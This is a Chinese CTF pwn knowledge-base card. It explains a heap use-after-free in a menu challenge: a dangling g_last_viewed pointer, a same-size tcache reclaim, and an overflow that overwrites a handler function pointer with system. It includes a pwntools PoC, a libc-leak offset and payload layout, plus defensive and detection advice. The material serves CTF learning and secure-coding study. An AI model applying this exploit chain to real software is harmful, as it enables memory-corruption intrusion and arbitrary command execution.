---
id: ctf-pwn-uaf-last-viewed-handler-action-template-reclaim-system
title: 菜单堆题 UAF 全局悬垂指针：delete 只清数组槽不清 g_last_viewed，create_action_template 同尺寸 malloc(0x68) 重占并借 0x48 读越界覆盖 handler → system("/bin/sh")
type: scenario
domain: ctf
path: ctf/pwn
technique: uaf-last-viewed-handler-action-template-reclaim-system
tags:
- ctf
- pwn
- heap
- uaf
- tcache
- function-pointer
- handler
- glibc-235
cve: []
severity: medium
confidence: high
status: draft
created: '2026-12-25'
updated: '2026-12-25'
url: /docs/ctf/pwn/ctf-pwn-uaf-last-viewed-handler-action-template-reclaim-system/
draft: false
kb_aliases:
- g_last_viewed UAF
- delete 不清 g_last_viewed
- create_action_template 覆盖 handler
- handler(note) 函数指针劫持
- 0x68 堆块重占
- Crew handler UAF
---

## 一句话结论

菜单堆题的 `Crew` 结构 `{name[32]; note[64]; handler;}`（sizeof 0x68）里：`show_crew` 会把全局 `g_last_viewed` 设为某个 `Crew*`；`delete_crew` 在 `free(g_crew[index])` 后只把数组槽置 nullptr、不清 `g_last_viewed`（悬垂指针）；`create_action_template` 恰好 `malloc(0x68)` 并 `read(0, tmpl, 0x20)` + `read(0, tmpl->note, 0x48)`（0x20 + 0x48 = 0x68，越过 note 覆盖 handler），重占已释放块并把 handler 改成 system；最后 `run_last_report` 执行 `g_last_viewed->handler(&g_last_viewed->note)`，note 开头放 `"/bin/sh\0"` → `system("/bin/sh")`。

## 原理

- **结构体布局**：`name` +0x00（32 字节）、`note` +0x20（64 字节）、`handler` +0x60（8 字节函数指针）；`sizeof == 0x68`，`malloc(0x68)` 对应 0x70 的 chunk（tcache 0x70 bin）。
- **释放端（UAF 根因）**：`delete_crew` 里 `if (index != -2 && g_crew[index] != nullptr) { free(g_crew[index]); g_crew[index] = nullptr; g_audit_log("[audit] crew deleted"); puts("deleted"); }`——只清 `g_crew` 槽，**不清 `g_last_viewed`**。
- **使用端**：`run_last_report()` 就是 `g_last_viewed->handler(&g_last_viewed->note);`——从块 +0x60 取函数指针调用，rdi = 块 +0x20（note 首地址）。
- **重占与越界**：`create_action_template()`：`tmpl = malloc(0x68); read(0, tmpl, 0x20); read(0, tmpl->note, 0x48); g_action_template = tmpl;`——title 写 name（+0x00 起 0x20），content 写 note（+0x20 起 0x48 字节，正好覆盖 note 0x40 + handler 8 字节）。
- **为什么能占回**：glibc 2.35 的 tcache 后进先出，delete 后同尺寸的 `malloc(0x68)` 直接取回刚 free 的块（同一线程，无需伪造 fd）。
- **参数布局**：rdi 指向 chunk+0x20 → note 起始放 `"/bin/sh\0"`，+0x28..+0x5f 填 `A`（0x38 字节），+0x60 写 system → 调用 `system("/bin/sh")`。
- **libc 泄露**：`show_crew` 的负索引兜底分支（index ≤ -3）`printf("handler: %p\n", g_audit_log)` 泄露 libc 指针，libc 基址 = leak − 0x80e10，`system = libc_base + libc.sym['system']`（详见关联卡）。
- 先 `show(0)` 再 `delete(0)`：show 把 `g_last_viewed` 设为 `g_crew[0]`，delete 释放它 → `g_last_viewed` 悬垂。

## 触发条件

- 菜单堆题（add / show / edit / run last viewed report / delete / create action template），glibc 2.35（原文 libc 为 Ubuntu GLIBC 2.35-0ubuntu3.15，本地用 patchelf 换 interpreter 与 libc 对齐远程）。
- `delete_crew` 不清 `g_last_viewed`；`create_action_template` 的 note 读长度 0x48 超出 note 字段 0x40。
- 可经 show 接口设置 `g_last_viewed`（index 0..7 或 8 = captain）。

## 利用步骤

1. `add(0, "aaaa", "aaaa")`；`show(0)` → `g_last_viewed = g_crew[0]`。
2. `delete(0)` → `free(g_crew[0])` 且 `g_crew[0] = nullptr`，`g_last_viewed` 仍指向已释放块。
3. 泄露 libc：`show(-3)` 走 else 分支打印 `g_audit_log` → `libc_base = leak − 0x80e10`，`system = libc_base + libc.sym['system']`。
4. `create_action_template("tmpl", payload)`：payload = `b"/bin/sh\0" + b"A"*0x38 + p64(system)` → malloc(0x68) 重占 freed chunk，note 写 0x48 字节覆盖 handler。
5. `run_last_report()` → `g_last_viewed->handler(&g_last_viewed->note)` = `system("/bin/sh")` → 拿 shell。

## PoC

```python
from pwn import *

# 菜单交互封装（原文 exp 中的 add/show/edit/run/delete/create）
add(0, b"aaaa", b"aaaa")
show(0)                      # g_last_viewed = g_crew[0]
delete(0)                    # free(g_crew[0]); g_last_viewed 悬垂（UAF）

show(-3)                     # else 分支：printf("handler: %p\n", g_audit_log)
leak = int(io.recv(14), 16)
libc_base = leak - 0x80e10
system = libc_base + libc.sym["system"]

payload  = b"/bin/sh\x00"    # +0x20 起（rdi 最终指向这里）
payload += b"A" * 0x38       # +0x28..+0x5f 填充
payload += p64(system)       # +0x60 覆盖 handler
create_action_template(b"tmpl", payload)   # malloc(0x68) 重占 + note 读 0x48 越界

run_last_report()            # g_last_viewed->handler(&g_last_viewed->note) -> system("/bin/sh")
io.interactive()
```

## 变体与关联

- 变体：若没有 create_action_template 这种同尺寸分配，可用其它同尺寸 malloc 路径（如 add_crew）重占；若没有越界读，可借 edit 接口覆盖 handler；有 safe-linking 也不影响本链（不伪造 fd，直接取回 tcache 头）。
- 关联：[[ctf-pwn-show-crew-negative-index-g-audit-log-libc-leak]]（同题的 libc 泄露分支）、[[ctf-pwn-servant-uaf-funcptr-overwrite-secret-system]]、[[ctf-pwn-uaf-fastbin-reuse-record-funcptr-system-dollar0]]、[[ctf-pwn-menu-uaf-heap-overflow-tcache-poison-freehook-system]]、[[ctf-pwn-awdp-uaf-free-patch]]（free 后置空补丁，正对应本卡释放端缺陷）。
- 边界：需 glibc 2.35 环境；`read(0, tmpl->note, 0x48)` 的越界是覆盖 handler 的关键，若只有 0x40 则不成立；`run_last_report` 的 `handler` 调用以 `&note` 为参数，所以 `"/bin/sh"` 必须落在 +0x20。

## 检测与防御

- 审计/出题视角：`free` 后把所有别名（`g_crew[index]` 与 `g_last_viewed`）一并置空；读入长度不得超过字段大小（note 0x40 不能读 0x48）；函数指针不要与可写字符串放在同一结构里。
- 现实防御：C/C++ 中用 RAII/智能指针、free 后置 NULL；启用 ASan 等 UAF 检测；对不可信输入的长度做上界校验。
- 检测：对同一地址 free 后仍被读取/调用的行为（UAF）告警；tcache 同尺寸重占后函数指针变化。
